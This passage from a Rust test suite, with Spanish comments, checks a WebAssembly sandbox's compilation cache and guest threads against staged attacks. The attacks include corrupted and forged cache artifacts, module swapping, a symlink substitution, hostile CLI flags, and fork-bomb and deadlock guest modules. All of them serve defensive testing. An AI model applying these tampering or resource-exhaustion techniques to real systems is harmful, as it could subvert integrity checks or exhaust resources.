            let pid_a = host.abi_child_pid(s_a, inst_a).unwrap().unwrap();
            let status_a = fs::read_to_string(format!("/proc/{pid_a}/status")).unwrap();
            assert!(
                status_a.lines().any(|l| l.trim() == "Seccomp:\t2"),
                "hijo AOT debe conservar Seccomp: 2"
            );
            let rep_a = host.step_abi_app(s_a, inst_a, 16, 16, vec![]).unwrap();
            let px_a = rep_a.presented.unwrap().2;
            let st_cold = host.aot_cache_stats().unwrap().unwrap();
            assert_eq!(st_cold.misses, 1);
            assert_eq!(st_cold.hits, 0);
            assert_eq!(st_cold.entries, 1);
            assert!(st_cold.total_bytes > 0);
            host.destroy_abi_app(s_a, inst_a).unwrap();

            // Warm reopens en otra sesión/origen: acierto de caché, PID distinto, mismo píxel, más rápido.
            let mut warm_times = Vec::with_capacity(3);
            let mut last_pid = pid_a;
            for i in 0..3u64 {
                let tab_b = host.open_tab(origin_b.clone()).unwrap();
                let s_b = host.tab_session(tab_b).unwrap();
                let tw = Instant::now();
                let inst_b = host.spawn_abi_app(s_b, &wasm, 1, 1).unwrap();
                warm_times.push(tw.elapsed());
                let pid_b = host.abi_child_pid(s_b, inst_b).unwrap().unwrap();
                assert_ne!(pid_b, last_pid);
                last_pid = pid_b;
                let rep_b = host
                    .step_abi_app(s_b, inst_b, 16, 32 + i * 16, vec![])
                    .unwrap();
                assert_eq!(rep_b.presented.unwrap().2, px_a);
                host.destroy_abi_app(s_b, inst_b).unwrap();
                host.close_tab(tab_b).unwrap();
            }
            warm_times.sort();
            let warm_median = warm_times[1];
            eprintln!(
                "AOT01 timing: cold={:.2}ms warm_median={:.2}ms (samples={:?})",
                cold_ms.as_secs_f64() * 1000.0,
                warm_median.as_secs_f64() * 1000.0,
                warm_times
            );
            assert!(
                warm_median < cold_ms,
                "esperaba reapertura AOT ({warm_median:?}) más rápida que compilación en frío ({cold_ms:?})"
            );
            let st_warm = host.aot_cache_stats().unwrap().unwrap();
            assert_eq!(st_warm.hits, 3);
            assert_eq!(st_warm.misses, 1);

            host.shutdown();
            assert!(live_children().is_empty());
            let _ = fs::remove_dir_all(&cache_dir);
        });
    }

    #[test]
    fn abi_aot_cache_tamper_version_mismatch_and_quota_attack() {
        supervised(
            "aot01_process::abi_aot_cache_tamper_version_mismatch_and_quota_attack",
            || {
                let cache_dir = temp_cache_dir("attack");
                let sentinel = cache_dir
                    .parent()
                    .unwrap()
                    .join(format!("wasos-aot01-sentinel-{}.txt", std::process::id()));
                fs::write(&sentinel, b"DO-NOT-TOUCH").unwrap();

                let w1 = heavy_compile_wasm(12, 101);
                let w2 = heavy_compile_wasm(12, 202);
                let w3 = heavy_compile_wasm(12, 303);
                let origin = VerifiedOrigin::https("aot-att.wasos.local", None).unwrap();

                let host = boot_with_aot(&cache_dir, AotCacheLimits::default());
                let tab = host.open_tab(origin.clone()).unwrap();
                let s = host.tab_session(tab).unwrap();
                let fp_default = host.abi_aot_engine_fingerprint(Some(s)).unwrap();

                // Primer arranque: genera artefacto válido en disco.
                let inst = host.spawn_abi_app(s, &w1, 1, 1).unwrap();
                let expected_px = host
                    .step_abi_app(s, inst, 16, 16, vec![])
                    .unwrap()
                    .presented
                    .unwrap()
                    .2;
                host.destroy_abi_app(s, inst).unwrap();
                let path = host
                    .aot_cache_artifact_path(&w1, fp_default)
                    .unwrap()
                    .unwrap();
                assert!(path.is_file());

                // 1) Corrupción de bytes en disco -> rechazo BLAKE3 + recompilación segura.
                let mut raw = fs::read(&path).unwrap();
                raw[108] ^= 0xFF;
                fs::write(&path, &raw).unwrap();
                let inst = host.spawn_abi_app(s, &w1, 1, 1).unwrap();
                assert_eq!(
                    host.step_abi_app(s, inst, 16, 32, vec![])
                        .unwrap()
                        .presented
                        .unwrap()
                        .2,
                    expected_px
                );
                host.destroy_abi_app(s, inst).unwrap();
                let st1 = host.aot_cache_stats().unwrap().unwrap();
                assert!(st1.rejections >= 1);

                // 2) Envoltorio forjado con MAC inválido ([0x55; 32]) sobre cuerpo basura ->
                //    AotDiskCache lo rechaza en parse_envelope (BLAKE3 con clave), incrementa
                //    rejections y recompila de forma segura desde el .wasm verificado.
                let garbage = b"NOT-A-VALID-CWASM-ELF-IMAGE";
                let mut forged = Vec::with_capacity(108 + garbage.len());
                forged.extend_from_slice(b"WASAO01\0");
                let mut raw_good = fs::read(&path).unwrap();
                forged.extend_from_slice(&raw_good[8..40]); // wasm_blake3 real
                forged.extend_from_slice(&fp_default); // engine_fp real
                forged.extend_from_slice(&(garbage.len() as u32).to_le_bytes());
                forged.extend_from_slice(&[0x55u8; 32]); // MAC con clave inválido
                forged.extend_from_slice(garbage);
                fs::write(&path, &forged).unwrap();
                let st_forged_before = host.aot_cache_stats().unwrap().unwrap();
                let inst = host.spawn_abi_app(s, &w1, 1, 1).unwrap();
                assert_eq!(
                    host.step_abi_app(s, inst, 16, 48, vec![])
                        .unwrap()
                        .presented
                        .unwrap()
                        .2,
                    expected_px
                );
                host.destroy_abi_app(s, inst).unwrap();
                let st_forged_after = host.aot_cache_stats().unwrap().unwrap();
                assert!(
                    st_forged_after.rejections > st_forged_before.rejections,
                    "debe incrementar rejections ante envoltorio forjado: before={st_forged_before:?}, after={st_forged_after:?}"
                );
                assert_eq!(
                    st_forged_after.hits, st_forged_before.hits,
                    "un envoltorio forjado nunca debe contabilizarse como hit"
                );

                // 3) Fingerprint distinto en cabecera -> rechazo fail-closed + recompilación.
                raw_good[40..72].fill(0x99);
                fs::write(&path, &raw_good).unwrap();
                let rej_before = host.aot_cache_stats().unwrap().unwrap().rejections;
                let inst = host.spawn_abi_app(s, &w1, 1, 1).unwrap();
                assert_eq!(
                    host.step_abi_app(s, inst, 16, 64, vec![])
                        .unwrap()
                        .presented
                        .unwrap()
                        .2,
                    expected_px
                );
                host.destroy_abi_app(s, inst).unwrap();
                assert!(host.aot_cache_stats().unwrap().unwrap().rejections > rej_before);

                // 4) Perfil pesado tiene huella distinta y no colisiona con el perfil por defecto.
                let _ = host.grant_session_heavy_profile(s, None).unwrap();
                let fp_heavy = host.abi_aot_engine_fingerprint(Some(s)).unwrap();
                assert_ne!(fp_heavy, fp_default);
                let hits_before = host.aot_cache_stats().unwrap().unwrap().hits;
                let inst_h1 = host.spawn_abi_app(s, &w1, 1, 1).unwrap();
                host.destroy_abi_app(s, inst_h1).unwrap();
                assert_eq!(host.aot_cache_stats().unwrap().unwrap().hits, hits_before);
                let inst_h2 = host.spawn_abi_app(s, &w1, 1, 1).unwrap();
                host.destroy_abi_app(s, inst_h2).unwrap();
                assert_eq!(
                    host.aot_cache_stats().unwrap().unwrap().hits,
                    hits_before + 1
                );
                host.revoke_session_abi_profile(s);

                // 5) Ataque symlink: reemplazar .cwasm por enlace simbólico a archivo externo.
                let _ = fs::remove_file(&path);
                std::os::unix::fs::symlink(&sentinel, &path).unwrap();
                let rej_sym = host.aot_cache_stats().unwrap().unwrap().rejections;
                let inst_s = host.spawn_abi_app(s, &w1, 1, 1).unwrap();
                assert_eq!(
                    host.step_abi_app(s, inst_s, 16, 80, vec![])
                        .unwrap()
                        .presented
                        .unwrap()
                        .2,
                    expected_px
                );
                host.destroy_abi_app(s, inst_s).unwrap();
                assert!(host.aot_cache_stats().unwrap().unwrap().rejections > rej_sym);
                assert_eq!(fs::read(&sentinel).unwrap(), b"DO-NOT-TOUCH");

                host.shutdown();

                // 6) Cuota y desalojo LRU en disco (máx 2 entradas).
                let quota_dir = temp_cache_dir("quota");
                let host_q = boot_with_aot(
                    &quota_dir,
                    AotCacheLimits::new(2, 16 * 1024 * 1024, 32 * 1024 * 1024).unwrap(),
                );
                let tab_q = host_q.open_tab(origin).unwrap();
                let s_q = host_q.tab_session(tab_q).unwrap();
                for w in [&w1, &w2, &w3] {
                    let i = host_q.spawn_abi_app(s_q, w, 1, 1).unwrap();
                    host_q.destroy_abi_app(s_q, i).unwrap();
                }
                let st_q = host_q.aot_cache_stats().unwrap().unwrap();
                assert!(st_q.evictions >= 1, "esperaba al menos 1 desalojo LRU");
                assert!(st_q.entries <= 2, "excedió max_entries=2: {}", st_q.entries);
                let on_disk = dir_cwasm_bytes(&quota_dir);
                assert_eq!(on_disk, st_q.total_bytes);
                assert!(on_disk <= 32 * 1024 * 1024);

                host_q.shutdown();
                assert!(live_children().is_empty());
                let _ = fs::remove_file(&sentinel);
                let _ = fs::remove_dir_all(&cache_dir);
                let _ = fs::remove_dir_all(&quota_dir);
            },
        );
    }

    #[test]
    fn abi_aot_cache_swapped_module_rejected_on_restart() {
        supervised(
            "aot01_process::abi_aot_cache_swapped_module_rejected_on_restart",
            || {
                let cache_dir = temp_cache_dir("swap_e2e_cache");
                let state_dir = temp_cache_dir("swap_e2e_state");
                let key_path = state_dir.join("aot.key");
                let w_good = heavy_compile_wasm(16, 111);
                let w_other = heavy_compile_wasm(16, 222);
                let origin = VerifiedOrigin::https("aot-swap.wasos.local", None).unwrap();

                let host1 = boot_with_aot_and_key(&cache_dir, &key_path, AotCacheLimits::default());
                let tab = host1.open_tab(origin.clone()).unwrap();
                let s = host1.tab_session(tab).unwrap();
                let fp = host1.abi_aot_engine_fingerprint(Some(s)).unwrap();

                let inst_good = host1.spawn_abi_app(s, &w_good, 1, 1).unwrap();
                let px_good = host1
                    .step_abi_app(s, inst_good, 16, 16, vec![])
                    .unwrap()
                    .presented
                    .unwrap()
                    .2;
                host1.destroy_abi_app(s, inst_good).unwrap();

                let inst_other = host1.spawn_abi_app(s, &w_other, 1, 1).unwrap();
                let px_other = host1
                    .step_abi_app(s, inst_other, 16, 32, vec![])
                    .unwrap()
                    .presented
                    .unwrap()
                    .2;
                host1.destroy_abi_app(s, inst_other).unwrap();
                assert_ne!(px_good, px_other);

                let path_good = host1.aot_cache_artifact_path(&w_good, fp).unwrap().unwrap();
                let path_other = host1
                    .aot_cache_artifact_path(&w_other, fp)
                    .unwrap()
                    .unwrap();
                let raw_good = fs::read(&path_good).unwrap();
                let raw_other = fs::read(&path_other).unwrap();
                host1.shutdown();

                // Ataque: sustituir el artefacto de w_good por el cuerpo real compilado de w_other
                // manteniendo la cabecera de w_good (y luego probando también copiar raw_other íntegro).
                let mut swapped = Vec::with_capacity(108 + raw_other.len() - 108);
                swapped.extend_from_slice(&raw_good[..72]);
                swapped.extend_from_slice(&raw_other[72..]); // len + mac + body reales de w_other
                fs::write(&path_good, &swapped).unwrap();

                let host2 = boot_with_aot_and_key(&cache_dir, &key_path, AotCacheLimits::default());
                let rej_after_open = host2.aot_cache_stats().unwrap().unwrap().rejections;
                assert!(
                    rej_after_open >= 1,
                    "debe rechazar w_good manipulado en scan_root"
                );
                assert!(!path_good.exists());

                let tab2 = host2.open_tab(origin.clone()).unwrap();
                let s2 = host2.tab_session(tab2).unwrap();
                let inst2 = host2.spawn_abi_app(s2, &w_good, 1, 1).unwrap();
                let px_got = host2
                    .step_abi_app(s2, inst2, 16, 16, vec![])
                    .unwrap()
                    .presented
                    .unwrap()
                    .2;
                assert_eq!(
                    px_got, px_good,
                    "nunca debe ejecutarse w_other en lugar de w_good"
                );
                assert_ne!(px_got, px_other);
                host2.destroy_abi_app(s2, inst2).unwrap();

                // Copiar directamente el sobre íntegro válido de w_other sobre path_good también se rechaza.
                let host2_path_good = host2.aot_cache_artifact_path(&w_good, fp).unwrap().unwrap();
                host2.shutdown();
                fs::write(&host2_path_good, &raw_other).unwrap();

                let host3 = boot_with_aot_and_key(&cache_dir, &key_path, AotCacheLimits::default());
                assert!(host3.aot_cache_stats().unwrap().unwrap().rejections >= 1);
                let tab3 = host3.open_tab(origin).unwrap();
                let s3 = host3.tab_session(tab3).unwrap();
                let inst3 = host3.spawn_abi_app(s3, &w_good, 1, 1).unwrap();
                let px_got3 = host3
                    .step_abi_app(s3, inst3, 16, 16, vec![])
                    .unwrap()
                    .presented
                    .unwrap()
                    .2;
                assert_eq!(px_got3, px_good);
                // w_other sigue siendo hit válido entre reinicios con la clave fuera de caché.
                let hits_before = host3.aot_cache_stats().unwrap().unwrap().hits;
                let inst_o3 = host3.spawn_abi_app(s3, &w_other, 1, 1).unwrap();
                let px_o3 = host3
                    .step_abi_app(s3, inst_o3, 16, 32, vec![])
                    .unwrap()
                    .presented
                    .unwrap()
                    .2;
                assert_eq!(px_o3, px_other);
                assert_eq!(
                    host3.aot_cache_stats().unwrap().unwrap().hits,
                    hits_before + 1
                );
                host3.destroy_abi_app(s3, inst_o3).unwrap();
                host3.destroy_abi_app(s3, inst3).unwrap();
                host3.shutdown();

                #[cfg(unix)]
                {
                    use std::os::unix::fs::MetadataExt;
                    let key_mode = fs::symlink_metadata(&key_path).unwrap().mode() & 0o777;
                    let dir_mode = fs::symlink_metadata(&cache_dir).unwrap().mode() & 0o777;
                    assert_eq!(key_mode, 0o600);
                    assert_eq!(dir_mode, 0o700);
                }

                assert!(live_children().is_empty());
                let _ = fs::remove_dir_all(&cache_dir);
                let _ = fs::remove_dir_all(&state_dir);
            },
        );
    }

    #[test]
    fn abi_aot_zerocopy_fd_and_fast_reopen() {
        supervised("aot01_process::abi_aot_zerocopy_fd_and_fast_reopen", || {
            let cache_dir = temp_cache_dir("aot02_zc");
            let wasm = heavy_compile_wasm(400, 0x2468);
            let origin = VerifiedOrigin::https("aot02.wasos.local", None).unwrap();

            let host = boot_with_aot(&cache_dir, AotCacheLimits::default());
            let tab_a = host.open_tab(origin.clone()).unwrap();
            let s_a = host.tab_session(tab_a).unwrap();

            let inst_a = host.spawn_abi_app(s_a, &wasm, 1, 1).unwrap();
            let px_a = host
                .step_abi_app(s_a, inst_a, 16, 16, vec![])
                .unwrap()
                .presented
                .unwrap()
                .2;
            host.destroy_abi_app(s_a, inst_a).unwrap();

            // Reapertura cálida: `.cwasm` se entrega por `memfd` sellado (`ABI_AOT_FD = 5`),
            // `Seccomp: 2` sigue activo y el FD 5 ya está cerrado antes de ejecutar el guest.
            let tab_b = host.open_tab(origin).unwrap();
            let s_b = host.tab_session(tab_b).unwrap();
            let inst_b = host.spawn_abi_app(s_b, &wasm, 1, 1).unwrap();
            let pid_b = host.abi_child_pid(s_b, inst_b).unwrap().unwrap();
            let status_b = fs::read_to_string(format!("/proc/{pid_b}/status")).unwrap();
            assert!(
                status_b.lines().any(|l| l.trim() == "Seccomp:\t2"),
                "hijo AOT zero-copy debe conservar Seccomp: 2"
            );
            assert!(
                !Path::new(&format!("/proc/{pid_b}/fd/5")).exists(),
                "ABI_AOT_FD (fd 5) debe cerrarse tras mmap antes del sandbox"
            );
            let px_b = host
                .step_abi_app(s_b, inst_b, 16, 32, vec![])
                .unwrap()
                .presented
                .unwrap()
                .2;
            assert_eq!(px_b, px_a);
            assert_eq!(host.aot_cache_stats().unwrap().unwrap().hits, 1);

            host.destroy_abi_app(s_b, inst_b).unwrap();
            host.shutdown();
            assert!(live_children().is_empty());
            let _ = fs::remove_dir_all(&cache_dir);
        });
    }

    #[test]
    fn abi_aot_zerocopy_tamper_and_writable_fd_attack() {
        supervised(
            "aot01_process::abi_aot_zerocopy_tamper_and_writable_fd_attack",
            || {
                use std::process::Command;
                use wasos_protocol::{AbiLimits, SessionId};
                use wasos_worker::ProcessAbiManager;
                // 1) Flags `--aot-fd` inválidos (duplicado o sin descriptor heredado) deben fallar cerrado.
                for bad_args in [
                    vec!["--abi-child", "--aot-fd"],
                    vec!["--abi-child", "--aot-fd", "--aot-fd"],
                ] {
                    let out = Command::new(env!("CARGO_BIN_EXE_wasos-app"))
                        .args(&bad_args)
                        .output()
                        .unwrap();
                    assert!(!out.status.success(), "flag hostil aceptado: {bad_args:?}");
                }

                // 2) Artefacto corrupto enviado por `memfd` sellado (`ABI_AOT_FD`):
                //    `Module::deserialize` lo rechaza fail-closed y recompila desde el `.wasm`.
                let wasm = heavy_compile_wasm(120, 0x1359);
                let mut mgr = ProcessAbiManager::with_limits(
                    env!("CARGO_BIN_EXE_wasos-app"),
                    ["--abi-child"],
                    AbiLimits::default(),
                )
                .unwrap();
                let bogus_cwasm = b"NOT-A-VALID-WASMTIME-CWASM-ARTIFACT";
                let (id, captured, aot_used) = mgr
                    .spawn_with_limits_aot_and_dispatcher(
                        SessionId(880),
                        &wasm,
                        1,
                        1,
                        None,
                        Some(bogus_cwasm),
                        true,
                        None,
                    )
                    .unwrap();
                assert!(!aot_used, "no debe marcar aot_used ante artefacto corrupto");
                assert!(
                    captured.is_some(),
                    "debe recompilar y capturar artefacto limpio"
                );
                let pid = mgr.child_pid(SessionId(880), id).unwrap();
                assert!(!Path::new(&format!("/proc/{pid}/fd/5")).exists());
                let rep = mgr.step_frame(SessionId(880), id, 16, 10, vec![]).unwrap();
                assert!(rep.presented.is_some());
                mgr.destroy(SessionId(880), id).unwrap();
                assert!(live_children().is_empty());
            },
        );
    }
}

#[cfg(all(
    feature = "abi",
    feature = "shell",
    feature = "surface",
    feature = "input"
))]
mod thr01_tests {
    use super::*;
    use wasos_protocol::{
        ABI_HEAVY_GUEST_THREADS, BackgroundTabPolicy, BackgroundTabScheduler, SessionId,
    };
    use wasos_worker::ProcessAbiManager;

    fn thread_count_from_status(status: &str) -> u32 {
        status_field(status, "Threads:")
            .and_then(|v| v.parse::<u32>().ok())
            .expect("campo Threads en /proc/<pid>/status")
    }

    fn parallel_barrier_wasm() -> Vec<u8> {
        // Dos hilos (principal + 1 worker) se sincronizan con una barrera real
        // en memoria compartida usando `i32.atomic.rmw.add` + `memory.atomic.wait32`
        // + `memory.atomic.notify`, y cada uno escribe una mitad del framebuffer RGBA 4x2.
        // Layout de memoria compartida (1 pagina):
        //   0..32   : framebuffer RGBA (4x2 = 32 bytes; pixels 0..3 = izq, 4..7 = der)
        //   64      : contador de barrera (i32)
        //   68      : resultado de join / diagnostico
        //   72      : acumulador de llamadas completadas (i32)
        wat::parse_str(
            r#"(module
                (import "wasos_v0" "memory" (memory 1 2 shared))
                (import "wasos_v0" "thread_spawn" (func $spawn (param i32) (result i32)))
                (import "wasos_v0" "thread_join" (func $join (param i32) (result i32)))
                (import "wasos_v0" "surface_present" (func $present (param i32 i32 i32) (result i32)))

                (func (export "wasos_init") (param i32 i32))

                (func (export "wasos_thread_entry") (param $arg i32)
                    (local $prev i32)
                    (local $color i32)
                    (local.set $color (local.get $arg))
                    ;; Escribir mitad derecha del framebuffer (bytes 16..32)
                    (i32.store (i32.const 16) (local.get $color))
                    (i32.store (i32.const 20) (local.get $color))
                    (i32.store (i32.const 24) (local.get $color))
                    (i32.store (i32.const 28) (local.get $color))
                    ;; Barrera rendezvous: incrementar y despertar al hilo principal
                    (local.set $prev (i32.atomic.rmw.add (i32.const 64) (i32.const 1)))
                    (drop (memory.atomic.notify (i32.const 64) (i32.const 1)))
                    ;; Esperar a que el hilo principal tambien llegue (contador == 2)
                    (loop $wait
                        (if (i32.lt_u (i32.atomic.load (i32.const 64)) (i32.const 2))
                            (then
                                (drop (memory.atomic.wait32 (i32.const 64) (i32.const 1) (i64.const 500000000)))
                                (br $wait)
                            )
                        )
                    )
                    (drop (i32.atomic.rmw.add (i32.const 72) (i32.const 1)))
                )

                (func (export "wasos_frame") (param $dt i32)
                    (local $tid i32)
                    (local $left i32)
                    (local $right i32)
                    (local.set $left (i32.or (i32.const 0xff000000) (i32.mul (local.get $dt) (i32.const 0x000100))))
                    (local.set $right (i32.add (i32.const 0xff000011) (i32.mul (local.get $dt) (i32.const 0x000001))))
                    ;; Resetear barrera
                    (i32.atomic.store (i32.const 64) (i32.const 0))
                    (i32.atomic.store (i32.const 72) (i32.const 0))
                    ;; Lanzar worker
                    (local.set $tid (call $spawn (local.get $right)))
                    (if (i32.lt_s (local.get $tid) (i32.const 1))
                        (then unreachable)
                    )
                    ;; Escribir mitad izquierda (bytes 0..16)
                    (i32.store (i32.const 0) (local.get $left))
                    (i32.store (i32.const 4) (local.get $left))
                    (i32.store (i32.const 8) (local.get $left))
                    (i32.store (i32.const 12) (local.get $left))
                    ;; Llegar a la barrera y esperar al worker
                    (drop (i32.atomic.rmw.add (i32.const 64) (i32.const 1)))
                    (drop (memory.atomic.notify (i32.const 64) (i32.const 1)))
                    (loop $wait
                        (if (i32.lt_u (i32.atomic.load (i32.const 64)) (i32.const 2))
                            (then
                                (drop (memory.atomic.wait32 (i32.const 64) (i32.const 1) (i64.const 500000000)))
                                (br $wait)
                            )
                        )
                    )
                    ;; Join del worker
                    (if (i32.ne (call $join (local.get $tid)) (i32.const 0))
                        (then unreachable)
                    )
                    (drop (call $present (i32.const 0) (i32.const 4) (i32.const 2)))
                )
            )"#,
        )
        .unwrap()
    }

    fn fork_bomb_wasm() -> Vec<u8> {
        // Intenta lanzar 64 hilos desde wasos_frame y cada worker intenta lanzar 1 hijo mas.
        wat::parse_str(
            r#"(module
                (import "wasos_v0" "memory" (memory 1 2 shared))
                (import "wasos_v0" "thread_spawn" (func $spawn (param i32) (result i32)))
                (import "wasos_v0" "thread_join" (func $join (param i32) (result i32)))
                (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))

                (data (i32.const 256) "ok")
                (data (i32.const 260) "cap")

                (func (export "wasos_init") (param i32 i32))

                (func (export "wasos_thread_entry") (param $arg i32)
                    ;; Intento recursivo de fork-bomb
                    (drop (call $spawn (i32.const 999)))
                    (drop (i32.atomic.rmw.add (i32.const 64) (i32.const 1)))
                )

                (func (export "wasos_frame") (param $dt i32)
                    (local $i i32)
                    (local $tid i32)
                    (local $rejected i32)
                    (local $ok_count i32)
                    (local.set $i (i32.const 0))
                    (local.set $rejected (i32.const 0))
                    (local.set $ok_count (i32.const 0))
                    ;; Ráfaga de 16 lanzamientos sin join previo para saturar el tope (2).
                    (loop $lp
                        (if (i32.lt_u (local.get $i) (i32.const 16))
                            (then
                                (local.set $tid (call $spawn (local.get $i)))
                                (if (i32.eq (local.get $tid) (i32.const -2))
                                    (then
                                        (local.set $rejected (i32.add (local.get $rejected) (i32.const 1)))
                                    )
                                    (else
                                        (if (i32.gt_s (local.get $tid) (i32.const 0))
                                            (then
                                                (i32.store
                                                    (i32.add (i32.const 1024) (i32.mul (local.get $ok_count) (i32.const 4)))
                                                    (local.get $tid)
                                                )
                                                (local.set $ok_count (i32.add (local.get $ok_count) (i32.const 1)))
                                            )
                                        )
                                    )
                                )
                                (local.set $i (i32.add (local.get $i) (i32.const 1)))
                                (br $lp)
                            )
                        )
                    )
                    (local.set $i (i32.const 0))
                    (loop $jp
                        (if (i32.lt_u (local.get $i) (local.get $ok_count))
                            (then
                                (drop (call $join (i32.load (i32.add (i32.const 1024) (i32.mul (local.get $i) (i32.const 4))))))
                                (local.set $i (i32.add (local.get $i) (i32.const 1)))
                                (br $jp)
                            )
                        )
                    )
                    (if (i32.gt_u (local.get $rejected) (i32.const 0))
                        (then (drop (call $log (i32.const 260) (i32.const 3))))
                        (else (drop (call $log (i32.const 256) (i32.const 2))))
                    )
                )
            )"#,
        )
        .unwrap()
    }

    fn worker_infinite_loop_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (import "wasos_v0" "memory" (memory 1 2 shared))
                (import "wasos_v0" "thread_spawn" (func $spawn (param i32) (result i32)))
                (import "wasos_v0" "thread_join" (func $join (param i32) (result i32)))
                (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))
                (data (i32.const 256) "wto")
                (func (export "wasos_init") (param i32 i32))
                (func (export "wasos_thread_entry") (param i32)
                    (loop $spin (br $spin))
                )
                (func (export "wasos_frame") (param i32)
                    (local $tid i32)
                    (local.set $tid (call $spawn (i32.const 1)))
                    (if (i32.eq (call $join (local.get $tid)) (i32.const -2))
                        (then (drop (call $log (i32.const 256) (i32.const 3))))
                    )
                )
            )"#,
        )
        .unwrap()
    }

    fn worker_deadlock_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (import "wasos_v0" "memory" (memory 1 2 shared))
                (import "wasos_v0" "thread_spawn" (func $spawn (param i32) (result i32)))
                (import "wasos_v0" "thread_join" (func $join (param i32) (result i32)))
                (func (export "wasos_init") (param i32 i32))
                (func (export "wasos_thread_entry") (param i32)
                    (drop (memory.atomic.wait32 (i32.const 0) (i32.const 0) (i64.const -1)))
                )
                (func (export "wasos_frame") (param i32)
                    (local $tid i32)
                    (local.set $tid (call $spawn (i32.const 1)))
                    (drop (call $join (local.get $tid)))
                )
            )"#,
        )
        .unwrap()
    }

    fn main_deadlock_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (import "wasos_v0" "memory" (memory 1 2 shared))
                (func (export "wasos_init") (param i32 i32))
                (func (export "wasos_thread_entry") (param i32))
                (func (export "wasos_frame") (param i32)
                    (drop (memory.atomic.wait32 (i32.const 0) (i32.const 0) (i64.const -1)))
                )
            )"#,
        )
        .unwrap()
    }

    #[test]
    fn abi_wasm_threads_parallel_work_and_shutdown() {
        supervised(
            "thr01_tests::abi_wasm_threads_parallel_work_and_shutdown",
            || {
                assert!(live_children().is_empty());
                let host = wasos_app::boot().unwrap();
                assert!(host.remove_abi());
                host.install_abi_process().unwrap();

                let origin = VerifiedOrigin::https("thr.wasos.example", None).unwrap();
                let tab = host.open_tab(origin).unwrap();
                let session = host.tab_session(tab).unwrap();
                let surf = host
                    .create_tab_surface(tab, Rect::new(0, 48, 4, 2).unwrap())
                    .unwrap();

                let wasm = parallel_barrier_wasm();

                // Bajo el perfil por defecto (max_guest_threads == 0), el módulo shared debe rechazarse.
                let default_err = host.spawn_abi_app(session, &wasm, 4, 2).unwrap_err();
                assert!(
                    matches!(
                        default_err,
                        AbiError::InvalidModule | AbiError::ForbiddenImport
                    ),
                    "esperaba rechazo sin perfil pesado, obtuvo {default_err:?}"
                );

                // Conceder perfil pesado consentido habilita wasm-threads acotado.
                let heavy = host.grant_session_heavy_profile(session, None).unwrap();
                assert_eq!(heavy.max_guest_threads, ABI_HEAVY_GUEST_THREADS);

                let inst = host.spawn_abi_app(session, &wasm, 4, 2).unwrap();
                let pid = host.abi_child_pid(session, inst).unwrap().unwrap();

                let parent_status = fs::read_to_string("/proc/self/status").unwrap();
                let parent_filters = seccomp_filter_count(&parent_status).unwrap();
                let status_text = fs::read_to_string(format!("/proc/{pid}/status")).unwrap();
                verify_seccomp_inheritance(parent_filters, &status_text).unwrap();
                assert_eq!(
                    status_field(&status_text, "CapEff:"),
                    Some("0000000000000000")
                );
                let threads = thread_count_from_status(&status_text);
                assert!(
                    threads <= 2 + ABI_HEAVY_GUEST_THREADS,
                    "hilos excesivos: {threads}"
                );
                let limits_text = fs::read_to_string(format!("/proc/{pid}/limits")).unwrap();
                assert_eq!(parse_limit(&limits_text, "Max processes"), Some((0, 0)));

                // Frame paralelo 1: dt = 16 -> left=0xff001000, right=0xff000021.
                host.activate_tab(tab).unwrap();
                let rep = host
                    .step_interactive_session(session, inst, surf, 16, 100)
                    .unwrap();
                assert!(rep.presented.is_some());
                assert_eq!(
                    host.surface_pixel(session, surf, 0, 0),
                    Ok(Some(ColorRgba::new(0x00, 0x10, 0x00, 0xff)))
                );
                assert_eq!(
                    host.surface_pixel(session, surf, 0, 1),
                    Ok(Some(ColorRgba::new(0x21, 0x00, 0x00, 0xff)))
                );

                // Pausa automática en segundo plano salvo [FONDO].
                let mut sched = BackgroundTabScheduler::new(BackgroundTabPolicy::Pause).unwrap();
                let now_ms = 132u64;
                assert!(!sched.should_step(tab, false, now_ms));
                assert!(sched.toggle_pinned(tab));
                assert!(sched.should_step(tab, false, now_ms));
                let rep2 = host
                    .step_interactive_session(session, inst, surf, 32, now_ms)
                    .unwrap();
                assert!(rep2.presented.is_some());
                assert_eq!(
                    host.surface_pixel(session, surf, 0, 0),
                    Ok(Some(ColorRgba::new(0x00, 0x20, 0x00, 0xff)))
                );
                assert_eq!(
                    host.surface_pixel(session, surf, 0, 1),
                    Ok(Some(ColorRgba::new(0x31, 0x00, 0x00, 0xff)))
                );
                assert!(!sched.toggle_pinned(tab));
                assert!(!sched.should_step(tab, false, now_ms + 16));

                // Cierre limpio sin hilos ni procesos huérfanos.
                assert_eq!(host.close_tab(tab), Ok(true));
                wait_no_pid(pid);
                host.shutdown();
                assert!(live_children().is_empty());
            },
        );
    }

    #[test]
    fn abi_wasm_threads_fork_bomb_and_deadlock_attack() {
        supervised(
            "thr01_tests::abi_wasm_threads_fork_bomb_and_deadlock_attack",
            || {
                assert!(live_children().is_empty());

                // 1) Flags CLI hostiles deben rechazarse antes de iniciar el runtime.
                for bad_args in [
                    vec!["--abi-child", "--threads=0"],
                    vec!["--abi-child", "--threads=9"],
                    vec!["--abi-child", "--threads=abc"],
                    vec!["--abi-child", "--threads=2", "--threads=2"],
                ] {
                    let out = Command::new(env!("CARGO_BIN_EXE_wasos-app"))
                        .args(&bad_args)
                        .output()
                        .unwrap();
                    assert!(!out.status.success(), "flag hostil aceptado: {bad_args:?}");
                }

                // 2) Fork-bomb (principal + recursivo en workers) contenido con tope estricto.
                let limits = AbiLimits::heavy_app_profile()
                    .with_max_guest_threads(2)
                    .unwrap()
                    .with_timeouts(300, 150)
                    .unwrap();
                let mut mgr = ProcessAbiManager::with_limits(
                    env!("CARGO_BIN_EXE_wasos-app"),
                    ["--abi-child"],
                    limits,
                )
                .unwrap()
                .with_timeouts(Duration::from_secs(5), Duration::from_millis(600));

                let safe_s = SessionId(701);
                let safe_id = mgr.spawn(safe_s, &interactive_wasm(), 4, 4).unwrap();

                let parent_threads_before =
                    thread_count_from_status(&fs::read_to_string("/proc/self/status").unwrap());

                let bomb_s = SessionId(702);
                let bomb_id = mgr.spawn(bomb_s, &fork_bomb_wasm(), 4, 4).unwrap();
                let bomb_pid = mgr.child_pid(bomb_s, bomb_id).unwrap();
                let bomb_status = fs::read_to_string(format!("/proc/{bomb_pid}/status")).unwrap();
                assert!(thread_count_from_status(&bomb_status) <= 2 + 2);
